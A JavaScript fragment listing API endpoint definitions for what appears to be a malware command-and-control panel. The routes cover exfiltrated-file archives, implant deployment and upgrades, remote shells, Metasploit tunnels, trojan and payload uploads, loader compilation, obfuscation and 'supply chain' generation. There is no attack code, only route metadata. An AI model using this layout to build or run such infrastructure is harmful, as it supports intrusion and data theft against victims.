      params: [],
    },
    {
      id: 'delete-api-chat-block-username', cat: 'system',
      method: 'DELETE', path: '/api/chat/block/{username}',
      title: 'Unblock User',
      desc: 'Unblock User',
      scope: 'system',
      params: [
        { name: 'username', in: 'path', type: 'text', required: true, placeholder: 'username' },
      ],
    },
    {
      id: 'get-api-chat-blocked', cat: 'system',
      method: 'GET', path: '/api/chat/blocked',
      title: 'Get Blocked',
      desc: 'Get Blocked',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-chat-dm', cat: 'system',
      method: 'POST', path: '/api/chat/dm',
      title: 'Open Dm',
      desc: 'Open Dm',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-chat-gifs-search', cat: 'system',
      method: 'GET', path: '/api/chat/gifs/search',
      title: 'Gifs Search',
      desc: 'Gifs Search',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-chat-gifs-trending', cat: 'system',
      method: 'GET', path: '/api/chat/gifs/trending',
      title: 'Gifs Trending',
      desc: 'Gifs Trending',
      scope: 'system',
      params: [],
    },
    {
      id: 'patch-api-chat-messages-msg-id', cat: 'system',
      method: 'PATCH', path: '/api/chat/messages/{msg_id}',
      title: 'Edit Message',
      desc: 'Edit Message',
      scope: 'system',
      params: [
        { name: 'msg_id', in: 'path', type: 'text', required: true, placeholder: 'msg_id' },
      ],
    },
    {
      id: 'delete-api-chat-messages-msg-id', cat: 'system',
      method: 'DELETE', path: '/api/chat/messages/{msg_id}',
      title: 'Delete Message',
      desc: 'Delete Message',
      scope: 'system',
      params: [
        { name: 'msg_id', in: 'path', type: 'text', required: true, placeholder: 'msg_id' },
      ],
    },
    {
      id: 'post-api-chat-messages-msg-id-pin', cat: 'system',
      method: 'POST', path: '/api/chat/messages/{msg_id}/pin',
      title: 'Pin Message',
      desc: 'Pin Message',
      scope: 'system',
      params: [
        { name: 'msg_id', in: 'path', type: 'text', required: true, placeholder: 'msg_id' },
      ],
    },
    {
      id: 'delete-api-chat-messages-msg-id-pin', cat: 'system',
      method: 'DELETE', path: '/api/chat/messages/{msg_id}/pin',
      title: 'Unpin Message',
      desc: 'Unpin Message',
      scope: 'system',
      params: [
        { name: 'msg_id', in: 'path', type: 'text', required: true, placeholder: 'msg_id' },
      ],
    },
    {
      id: 'post-api-chat-messages-msg-id-react', cat: 'system',
      method: 'POST', path: '/api/chat/messages/{msg_id}/react',
      title: 'React',
      desc: 'React',
      scope: 'system',
      params: [
        { name: 'msg_id', in: 'path', type: 'text', required: true, placeholder: 'msg_id' },
      ],
    },
    {
      id: 'get-api-chat-rooms', cat: 'system',
      method: 'GET', path: '/api/chat/rooms',
      title: 'List Rooms',
      desc: 'List Rooms',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-chat-rooms', cat: 'system',
      method: 'POST', path: '/api/chat/rooms',
      title: 'Create Group',
      desc: 'Create Group',
      scope: 'system',
      params: [],
    },
    {
      id: 'delete-api-chat-rooms-room-id', cat: 'system',
      method: 'DELETE', path: '/api/chat/rooms/{room_id}',
      title: 'Delete Room',
      desc: 'Delete Room',
      scope: 'system',
      params: [
        { name: 'room_id', in: 'path', type: 'text', required: true, placeholder: 'room_id' },
      ],
    },
    {
      id: 'post-api-chat-rooms-room-id-leave', cat: 'system',
      method: 'POST', path: '/api/chat/rooms/{room_id}/leave',
      title: 'Leave Room',
      desc: 'Leave Room',
      scope: 'system',
      params: [
        { name: 'room_id', in: 'path', type: 'text', required: true, placeholder: 'room_id' },
      ],
    },
    {
      id: 'get-api-chat-rooms-room-id-members', cat: 'system',
      method: 'GET', path: '/api/chat/rooms/{room_id}/members',
      title: 'Get Members',
      desc: 'Get Members',
      scope: 'system',
      params: [
        { name: 'room_id', in: 'path', type: 'text', required: true, placeholder: 'room_id' },
      ],
    },
    {
      id: 'post-api-chat-rooms-room-id-members', cat: 'system',
      method: 'POST', path: '/api/chat/rooms/{room_id}/members',
      title: 'Add Member',
      desc: 'Add Member',
      scope: 'system',
      params: [
        { name: 'room_id', in: 'path', type: 'text', required: true, placeholder: 'room_id' },
      ],
    },
    {
      id: 'get-api-chat-rooms-room-id-messages', cat: 'system',
      method: 'GET', path: '/api/chat/rooms/{room_id}/messages',
      title: 'Get Messages',
      desc: 'Get Messages',
      scope: 'system',
      params: [
        { name: 'room_id', in: 'path', type: 'text', required: true, placeholder: 'room_id' },
      ],
    },
    {
      id: 'post-api-chat-rooms-room-id-messages', cat: 'system',
      method: 'POST', path: '/api/chat/rooms/{room_id}/messages',
      title: 'Send Message',
      desc: 'Send Message',
      scope: 'system',
      params: [
        { name: 'room_id', in: 'path', type: 'text', required: true, placeholder: 'room_id' },
      ],
    },
    {
      id: 'get-api-chat-rooms-room-id-pinned', cat: 'system',
      method: 'GET', path: '/api/chat/rooms/{room_id}/pinned',
      title: 'List Pinned',
      desc: 'List Pinned',
      scope: 'system',
      params: [
        { name: 'room_id', in: 'path', type: 'text', required: true, placeholder: 'room_id' },
      ],
    },
    {
      id: 'post-api-chat-rooms-room-id-read', cat: 'system',
      method: 'POST', path: '/api/chat/rooms/{room_id}/read',
      title: 'Mark Read',
      desc: 'Mark Read',
      scope: 'system',
      params: [
        { name: 'room_id', in: 'path', type: 'text', required: true, placeholder: 'room_id' },
      ],
    },
    {
      id: 'post-api-chat-support', cat: 'system',
      method: 'POST', path: '/api/chat/support',
      title: 'Open Support Ticket',
      desc: 'Open Support Ticket',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-cleanup', cat: 'system',
      method: 'GET', path: '/api/cleanup',
      title: 'List Cleanups',
      desc: 'List Cleanups',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-cleanup-schedule', cat: 'system',
      method: 'POST', path: '/api/cleanup/schedule',
      title: 'Schedule Cleanup',
      desc: 'Schedule Cleanup',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-cleanup-cleanup-id', cat: 'system',
      method: 'GET', path: '/api/cleanup/{cleanup_id}',
      title: 'Cleanup Status',
      desc: 'Cleanup Status',
      scope: 'system',
      params: [
        { name: 'cleanup_id', in: 'path', type: 'text', required: true, placeholder: 'cleanup_id' },
      ],
    },
    {
      id: 'delete-api-cleanup-cleanup-id', cat: 'system',
      method: 'DELETE', path: '/api/cleanup/{cleanup_id}',
      title: 'Cancel Cleanup',
      desc: 'Cancel Cleanup',
      scope: 'system',
      params: [
        { name: 'cleanup_id', in: 'path', type: 'text', required: true, placeholder: 'cleanup_id' },
      ],
    },
    {
      id: 'get-api-config-session-id', cat: 'system',
      method: 'GET', path: '/api/config/{session_id}',
      title: 'Http Cmd Poll',
      desc: 'Http Cmd Poll',
      scope: 'system',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-covirt-setup', cat: 'system',
      method: 'POST', path: '/api/covirt/setup',
      title: 'Covirt Setup',
      desc: 'Covirt Setup',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-covirt-status', cat: 'system',
      method: 'GET', path: '/api/covirt/status',
      title: 'Covirt Status',
      desc: 'Covirt Status',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-dd-poll-agent-id-nonce', cat: 'system',
      method: 'GET', path: '/api/dd/poll/{agent_id}/{nonce}',
      title: 'Dd Poll',
      desc: 'Dd Poll',
      scope: 'system',
      params: [
        { name: 'agent_id', in: 'path', type: 'text', required: true, placeholder: 'agent_id' },
        { name: 'nonce', in: 'path', type: 'text', required: true, placeholder: 'nonce' },
      ],
    },
    {
      id: 'post-api-dd-upload-agent-id-nonce', cat: 'system',
      method: 'POST', path: '/api/dd/upload/{agent_id}/{nonce}',
      title: 'Dd Upload',
      desc: 'Dd Upload',
      scope: 'system',
      params: [
        { name: 'agent_id', in: 'path', type: 'text', required: true, placeholder: 'agent_id' },
        { name: 'nonce', in: 'path', type: 'text', required: true, placeholder: 'nonce' },
      ],
    },
    {
      id: 'post-api-detections-report', cat: 'system',
      method: 'POST', path: '/api/detections/report',
      title: 'Report Detection',
      desc: 'Report Detection',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-detections-stats', cat: 'system',
      method: 'GET', path: '/api/detections/stats',
      title: 'Detection Stats',
      desc: 'Detection Stats',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-donor-list', cat: 'system',
      method: 'GET', path: '/api/donor/list',
      title: 'List Donors',
      desc: 'List Donors',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-donor-upload', cat: 'system',
      method: 'POST', path: '/api/donor/upload',
      title: 'Upload Donor',
      desc: 'Upload Donor',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-download-build-id-filename', cat: 'system',
      method: 'GET', path: '/api/download/{build_id}/{filename}',
      title: 'Download',
      desc: 'Download',
      scope: 'system',
      params: [
        { name: 'build_id', in: 'path', type: 'text', required: true, placeholder: 'build_id' },
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'get-api-events', cat: 'system',
      method: 'GET', path: '/api/events',
      title: 'List Live Events',
      desc: 'List Live Events',
      scope: 'system',
      params: [],
    },
    {
      id: 'delete-api-events', cat: 'system',
      method: 'DELETE', path: '/api/events',
      title: 'Purge Live Events',
      desc: 'Purge Live Events',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-exfil-archive-now', cat: 'exfil',
      method: 'POST', path: '/api/exfil/archive-now',
      title: 'Trigger Exfil Archive',
      desc: 'Trigger Exfil Archive',
      scope: 'exfil',
      params: [],
    },
    {
      id: 'get-api-exfil-archives', cat: 'exfil',
      method: 'GET', path: '/api/exfil/archives',
      title: 'List Exfil Archives',
      desc: 'List Exfil Archives',
      scope: 'exfil',
      params: [],
    },
    {
      id: 'post-api-exfil-dl-ticket', cat: 'exfil',
      method: 'POST', path: '/api/exfil/dl-ticket',
      title: 'Create Dl Ticket',
      desc: 'Issue a short-lived, opaque download ticket for a specific exfil file.',
      scope: 'exfil',
      params: [],
    },
    {
      id: 'get-api-exfil-dl-ticket', cat: 'exfil',
      method: 'GET', path: '/api/exfil/dl/{ticket}',
      title: 'Redeem Dl Ticket',
      desc: 'Redeem an opaque download ticket.  No JWT needed — ticket IS the credential.',
      scope: 'exfil',
      params: [
        { name: 'ticket', in: 'path', type: 'text', required: true, placeholder: 'ticket' },
      ],
    },
    {
      id: 'get-api-exfil-spoke-file-rel-path', cat: 'exfil',
      method: 'GET', path: '/api/exfil/spoke-file/{rel_path}',
      title: 'Spoke Serve File',
      desc: 'Spoke Serve File',
      scope: 'exfil',
      params: [
        { name: 'rel_path', in: 'path', type: 'text', required: true, placeholder: 'rel_path' },
      ],
    },
    {
      id: 'get-api-exfil-thumb-rel-path', cat: 'exfil',
      method: 'GET', path: '/api/exfil/thumb/{rel_path}',
      title: 'Exfil Thumb',
      desc: 'Exfil Thumb',
      scope: 'exfil',
      params: [
        { name: 'rel_path', in: 'path', type: 'text', required: true, placeholder: 'rel_path' },
      ],
    },
    {
      id: 'get-api-exploit-jobs', cat: 'exploit',
      method: 'GET', path: '/api/exploit/jobs',
      title: 'List Jobs',
      desc: 'Metasploit handler jobs, one per running tunnel.',
      scope: 'exploit',
      params: [],
    },
    {
      id: 'delete-api-exploit-jobs-job-id', cat: 'exploit',
      method: 'DELETE', path: '/api/exploit/jobs/{job_id}',
      title: 'Stop Job',
      desc: 'Stop the tunnel that owns this MSF job id.',
      scope: 'exploit',
      params: [
        { name: 'job_id', in: 'path', type: 'text', required: true, placeholder: 'job_id' },
      ],
    },
    {
      id: 'get-api-exploit-stage-token', cat: 'exploit',
      method: 'GET', path: '/api/exploit/stage/{token}',
      title: 'Serve Stage',
      desc: 'Serve Stage',
      scope: 'exploit',
      params: [
        { name: 'token', in: 'path', type: 'text', required: true, placeholder: 'token' },
      ],
    },
    {
      id: 'get-api-exploit-status', cat: 'exploit',
      method: 'GET', path: '/api/exploit/status',
      title: 'Exploit Status',
      desc: 'Exploit Status',
      scope: 'exploit',
      params: [],
    },
    {
      id: 'get-api-exploit-tunnels', cat: 'exploit',
      method: 'GET', path: '/api/exploit/tunnels',
      title: 'List Tunnels',
      desc: 'Every MSF tunnel this server is relaying (the UI polls this).',
      scope: 'exploit',
      params: [],
    },
    {
      id: 'get-api-gate-alerts', cat: 'gates',
      method: 'GET', path: '/api/gate/alerts',
      title: 'Gate Alerts',
      desc: 'Gate Alerts',
      scope: 'gates',
      params: [],
    },
    {
      id: 'post-api-gate-dns', cat: 'gates',
      method: 'POST', path: '/api/gate/dns',
      title: 'Gate Dns Ingest',
      desc: 'Gate Dns Ingest',
      scope: 'gates',
      params: [],
    },
    {
      id: 'get-api-gate-health', cat: 'gates',
      method: 'GET', path: '/api/gate/health',
      title: 'Gate Health Check',
      desc: 'Gate Health Check',
      scope: 'gates',
      params: [],
    },
    {
      id: 'post-api-gate-health-report', cat: 'gates',
      method: 'POST', path: '/api/gate/health/report',
      title: 'Gate Health Report',
      desc: 'Gate Health Report',
      scope: 'gates',
      params: [],
    },
    {
      id: 'post-api-gate-heartbeat', cat: 'gates',
      method: 'POST', path: '/api/gate/heartbeat',
      title: 'Gate Heartbeat',
      desc: 'Gate Heartbeat',
      scope: 'gates',
      params: [],
    },
    {
      id: 'get-api-gate-heartbeats', cat: 'gates',
      method: 'GET', path: '/api/gate/heartbeats',
      title: 'List Heartbeats',
      desc: 'List Heartbeats',
      scope: 'gates',
      params: [],
    },
    {
      id: 'delete-api-gate-tcp-close-tunnel-id', cat: 'gates',
      method: 'DELETE', path: '/api/gate/tcp/close/{tunnel_id}',
      title: 'Tcp Tunnel Close',
      desc: 'Tcp Tunnel Close',
      scope: 'gates',
      params: [
        { name: 'tunnel_id', in: 'path', type: 'text', required: true, placeholder: 'tunnel_id' },
      ],
    },
    {
      id: 'post-api-gate-tcp-open', cat: 'gates',
      method: 'POST', path: '/api/gate/tcp/open',
      title: 'Tcp Tunnel Open',
      desc: 'Tcp Tunnel Open',
      scope: 'gates',
      params: [],
    },
    {
      id: 'get-api-gate-tcp-recv-tunnel-id', cat: 'gates',
      method: 'GET', path: '/api/gate/tcp/recv/{tunnel_id}',
      title: 'Tcp Tunnel Recv',
      desc: 'Tcp Tunnel Recv',
      scope: 'gates',
      params: [
        { name: 'tunnel_id', in: 'path', type: 'text', required: true, placeholder: 'tunnel_id' },
      ],
    },
    {
      id: 'post-api-gate-tcp-send-tunnel-id', cat: 'gates',
      method: 'POST', path: '/api/gate/tcp/send/{tunnel_id}',
      title: 'Tcp Tunnel Send',
      desc: 'Tcp Tunnel Send',
      scope: 'gates',
      params: [
        { name: 'tunnel_id', in: 'path', type: 'text', required: true, placeholder: 'tunnel_id' },
      ],
    },
    {
      id: 'get-api-icon-list', cat: 'system',
      method: 'GET', path: '/api/icon/list',
      title: 'List Icons',
      desc: 'List Icons',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-icon-upload', cat: 'system',
      method: 'POST', path: '/api/icon/upload',
      title: 'Upload Icon',
      desc: 'Upload Icon',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-loader-fetch-load-id', cat: 'system',
      method: 'GET', path: '/api/loader/fetch/{load_id}',
      title: 'Fetch Loader Payload',
      desc: 'Fetch Loader Payload',
      scope: 'system',
      params: [
        { name: 'load_id', in: 'path', type: 'text', required: true, placeholder: 'load_id' },
      ],
    },
    {
      id: 'post-api-ollvm-setup', cat: 'system',
      method: 'POST', path: '/api/ollvm/setup',
      title: 'Ollvm Setup',
      desc: 'Ollvm Setup',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-ollvm-status', cat: 'system',
      method: 'GET', path: '/api/ollvm/status',
      title: 'Ollvm Status',
      desc: 'Ollvm Status',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-operators-online', cat: 'system',
      method: 'GET', path: '/api/operators/online',
      title: 'Operators Online',
      desc: 'Operators Online',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-payload-upload', cat: 'system',
      method: 'POST', path: '/api/payload/upload',
      title: 'Upload Payload',
      desc: 'Upload Payload',
      scope: 'system',
      params: [],
    },
    {
      id: 'delete-api-payload-filename', cat: 'system',
      method: 'DELETE', path: '/api/payload/{filename}',
      title: 'Delete Payload',
      desc: 'Delete Payload',
      scope: 'system',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'post-api-playbooks-pb-id-toggle', cat: 'playbooks',
      method: 'POST', path: '/api/playbooks/{pb_id}/toggle',
      title: 'Toggle Playbook',
      desc: 'Toggle Playbook',
      scope: 'playbooks',
      params: [
        { name: 'pb_id', in: 'path', type: 'text', required: true, placeholder: 'pb_id' },
      ],
    },
    {
      id: 'post-api-rd-frame', cat: 'system',
      method: 'POST', path: '/api/rd/frame',
      title: 'Rd Frame',
      desc: 'Rd Frame',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-relay-download-build-id-filename', cat: 'relay',
      method: 'GET', path: '/api/relay/download/{build_id}/{filename}',
      title: 'Download Relay',
      desc: 'Download Relay',
      scope: 'relay',
      params: [
        { name: 'build_id', in: 'path', type: 'text', required: true, placeholder: 'build_id' },
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'post-api-report', cat: 'system',
      method: 'POST', path: '/api/report',
      title: 'Http Exfil Upload',
      desc: 'Http Exfil Upload',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-schedules-sched-id-toggle', cat: 'schedules',
      method: 'POST', path: '/api/schedules/{sched_id}/toggle',
      title: 'Toggle Schedule',
      desc: 'Toggle Schedule',
      scope: 'schedules',
      params: [
        { name: 'sched_id', in: 'path', type: 'text', required: true, placeholder: 'sched_id' },
      ],
    },
    {
      id: 'delete-api-sessions-session-id', cat: 'sessions',
      method: 'DELETE', path: '/api/sessions/{session_id}',
      title: 'Delete Session Record',
      desc: 'Delete Session Record',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-sessions-session-id-deploy', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/deploy',
      title: 'Deploy To Session',
      desc: 'Lateral deploy: load a different implant through an existing session via reflective loader.',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'get-api-sessions-session-id-encrypt-keys', cat: 'sessions',
      method: 'GET', path: '/api/sessions/{session_id}/encrypt_keys',
      title: 'List Encrypt Keys',
      desc: 'List Encrypt Keys',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'delete-api-sessions-session-id-exfil', cat: 'sessions',
      method: 'DELETE', path: '/api/sessions/{session_id}/exfil',
      title: 'Delete Session Exfil',
      desc: 'Delete Session Exfil',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-sessions-session-id-lock', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/lock',
      title: 'Lock Session',
      desc: 'Lock Session',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'delete-api-sessions-session-id-lock', cat: 'sessions',
      method: 'DELETE', path: '/api/sessions/{session_id}/lock',
      title: 'Unlock Session',
      desc: 'Unlock Session',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'get-api-sessions-session-id-lock', cat: 'sessions',
      method: 'GET', path: '/api/sessions/{session_id}/lock',
      title: 'Get Lock',
      desc: 'Get Lock',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'delete-api-sessions-session-id-notes-note-id', cat: 'sessions',
      method: 'DELETE', path: '/api/sessions/{session_id}/notes/{note_id}',
      title: 'Delete Note',
      desc: 'Delete Note',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
        { name: 'note_id', in: 'path', type: 'text', required: true, placeholder: 'note_id' },
      ],
    },
    {
      id: 'post-api-sessions-session-id-patch', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/patch',
      title: 'Patch Config',
      desc: 'Patch Config',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'delete-api-sessions-session-id-queue-index', cat: 'sessions',
      method: 'DELETE', path: '/api/sessions/{session_id}/queue/{index}',
      title: 'Remove Queue Item',
      desc: 'Remove Queue Item',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
        { name: 'index', in: 'path', type: 'text', required: true, placeholder: 'index' },
      ],
    },
    {
      id: 'post-api-sessions-session-id-shell-stop', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/shell/stop',
      title: 'Shell Stop',
      desc: 'Shell Stop',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'get-api-sessions-session-id-staged-upload-id', cat: 'sessions',
      method: 'GET', path: '/api/sessions/{session_id}/staged/{upload_id}',
      title: 'Fetch Staged Upload',
      desc: 'Fetch Staged Upload',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
        { name: 'upload_id', in: 'path', type: 'text', required: true, placeholder: 'upload_id' },
      ],
    },
    {
      id: 'post-api-sessions-session-id-upgrade', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/upgrade',
      title: 'Upgrade Implant',
      desc: 'Upgrade Implant',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-sessions-session-id-upload', cat: 'sessions',
      method: 'POST', path: '/api/sessions/{session_id}/upload',
      title: 'Upload To Session',
      desc: 'Upload To Session',
      scope: 'sessions',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'get-api-settings', cat: 'system',
      method: 'GET', path: '/api/settings',
      title: 'Get Settings',
      desc: 'Get Settings',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-settings', cat: 'system',
      method: 'POST', path: '/api/settings',
      title: 'Update Settings',
      desc: 'Update Settings',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-settings-api-keys', cat: 'system',
      method: 'GET', path: '/api/settings/api-keys',
      title: 'List Api Keys',
      desc: 'List Api Keys',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-settings-api-keys', cat: 'system',
      method: 'POST', path: '/api/settings/api-keys',
      title: 'Create Api Key',
      desc: 'Create Api Key',
      scope: 'system',
      params: [],
    },
    {
      id: 'delete-api-settings-api-keys-key-id', cat: 'system',
      method: 'DELETE', path: '/api/settings/api-keys/{key_id}',
      title: 'Revoke Api Key Route',
      desc: 'Revoke Api Key Route',
      scope: 'system',
      params: [
        { name: 'key_id', in: 'path', type: 'text', required: true, placeholder: 'key_id' },
      ],
    },
    {
      id: 'delete-api-settings-api-keys-key-id-permanent', cat: 'system',
      method: 'DELETE', path: '/api/settings/api-keys/{key_id}/permanent',
      title: 'Delete Api Key Permanent',
      desc: 'Delete Api Key Permanent',
      scope: 'system',
      params: [
        { name: 'key_id', in: 'path', type: 'text', required: true, placeholder: 'key_id' },
      ],
    },
    {
      id: 'get-api-settings-domain', cat: 'system',
      method: 'GET', path: '/api/settings/domain',
      title: 'Get Custom Domain',
      desc: 'Get Custom Domain',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-settings-domain', cat: 'system',
      method: 'POST', path: '/api/settings/domain',
      title: 'Set Custom Domain',
      desc: 'Set Custom Domain',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-settings-notifications', cat: 'system',
      method: 'POST', path: '/api/settings/notifications',
      title: 'Save Notification Config',
      desc: 'Save Notification Config',
      scope: 'system',
      params: [],
    },
    {
      id: 'delete-api-settings-notifications-ntype', cat: 'system',
      method: 'DELETE', path: '/api/settings/notifications/{ntype}',
      title: 'Delete Notification Config',
      desc: 'Delete Notification Config',
      scope: 'system',
      params: [
        { name: 'ntype', in: 'path', type: 'text', required: true, placeholder: 'ntype' },
      ],
    },
    {
      id: 'get-api-settings-password-policy', cat: 'system',
      method: 'GET', path: '/api/settings/password-policy',
      title: 'Get Password Policy Public',
      desc: 'Get Password Policy Public',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-settings-relay-info', cat: 'system',
      method: 'GET', path: '/api/settings/relay-info',
      title: 'Get Relay Info',
      desc: 'Get Relay Info',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-shell-session-id-in', cat: 'system',
      method: 'GET', path: '/api/shell/{session_id}/in',
      title: 'Http Shell Input',
      desc: 'Http Shell Input',
      scope: 'system',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-shell-session-id-out', cat: 'system',
      method: 'POST', path: '/api/shell/{session_id}/out',
      title: 'Http Shell Output',
      desc: 'Http Shell Output',
      scope: 'system',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'get-api-spokes', cat: 'system',
      method: 'GET', path: '/api/spokes',
      title: 'List Spokes',
      desc: 'List Spokes',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-spokes-register', cat: 'system',
      method: 'POST', path: '/api/spokes/register',
      title: 'Spoke Register',
      desc: 'Spoke Register',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-spokes-spoke-id-disconnect', cat: 'system',
      method: 'POST', path: '/api/spokes/{spoke_id}/disconnect',
      title: 'Spoke Disconnect',
      desc: 'Spoke Disconnect',
      scope: 'system',
      params: [
        { name: 'spoke_id', in: 'path', type: 'text', required: true, placeholder: 'spoke_id' },
      ],
    },
    {
      id: 'post-api-spokes-spoke-id-drain', cat: 'system',
      method: 'POST', path: '/api/spokes/{spoke_id}/drain',
      title: 'Spoke Drain',
      desc: 'Spoke Drain',
      scope: 'system',
      params: [
        { name: 'spoke_id', in: 'path', type: 'text', required: true, placeholder: 'spoke_id' },
      ],
    },
    {
      id: 'post-api-stage-compile-loader', cat: 'system',
      method: 'POST', path: '/api/stage/compile-loader',
      title: 'Compile Loader',
      desc: 'Compile Loader',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-supplychain-generate', cat: 'system',
      method: 'POST', path: '/api/supplychain/generate',
      title: 'Generate Supply Chain',
      desc: 'Generate Supply Chain',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-trojan-analyze', cat: 'system',
      method: 'POST', path: '/api/trojan/analyze',
      title: 'Analyze Trojan',
      desc: 'Analyze Trojan',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-trojan-list', cat: 'system',
      method: 'GET', path: '/api/trojan/list',
      title: 'List Trojans',
      desc: 'List Trojans',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-trojan-upload', cat: 'system',
      method: 'POST', path: '/api/trojan/upload',
      title: 'Upload Trojan Exe',
      desc: 'Upload Trojan Exe',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-demo', cat: 'system',
      method: 'GET', path: '/demo',
      title: 'Landing Page Legacy',
      desc: 'Landing Page Legacy',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-healthz', cat: 'system',
      method: 'GET', path: '/healthz',
      title: 'Healthz',
      desc: 'Liveness/readiness check reporting DB reachability, drain state, and active listeners.',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-landing', cat: 'system',
      method: 'GET', path: '/landing',
      title: 'Landing Page',
      desc: 'Landing Page',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-landing-media-filename', cat: 'system',
      method: 'GET', path: '/landing/media/{filename}',
      title: 'Showcase Media',
      desc: 'Showcase Media',
      scope: 'system',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'get-payload-filename', cat: 'system',
      method: 'GET', path: '/payload/{filename}',
      title: 'Serve Payload',
      desc: 'Serve Payload',
      scope: 'system',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
    {
      id: 'get--filename', cat: 'system',
      method: 'GET', path: '/{filename}',
      title: 'Root Static',
      desc: 'Root Static',
      scope: 'system',
      params: [
        { name: 'filename', in: 'path', type: 'text', required: true, placeholder: 'filename' },
      ],
    },
  ]

  const ALL_CATEGORIES = [
    { id: 'sessions',  label: 'Sessions',  icon: '◉' },
    { id: 'builds',    label: 'Builds',    icon: '⬡' },
    { id: 'campaigns', label: 'Campaigns', icon: '⊙' },
    { id: 'exfil',     label: 'Exfil',     icon: '▼' },
    { id: 'loot',      label: 'Loot',      icon: '◈' },
    { id: 'playbooks', label: 'Playbooks', icon: '⊞' },
    { id: 'schedules', label: 'Schedules', icon: '◷' },
    { id: 'gates',     label: 'Gates',     icon: '⬢' },
    { id: 'relay',     label: 'Relay',     icon: '↻' },
    { id: 'delivery',  label: 'Delivery',  icon: '▷' },
    { id: 'badusb',    label: 'BadUSB',    icon: '◆' },
    { id: 'auth',      label: 'Auth',      icon: '⊛' },
    { id: 'exploit',   label: 'Exploit',   icon: '⊕' },
    { id: 'admin',     label: 'Admin',     icon: '⌘', adminOnly: true },
    { id: 'system',    label: 'System',    icon: '⚙' },
  ]

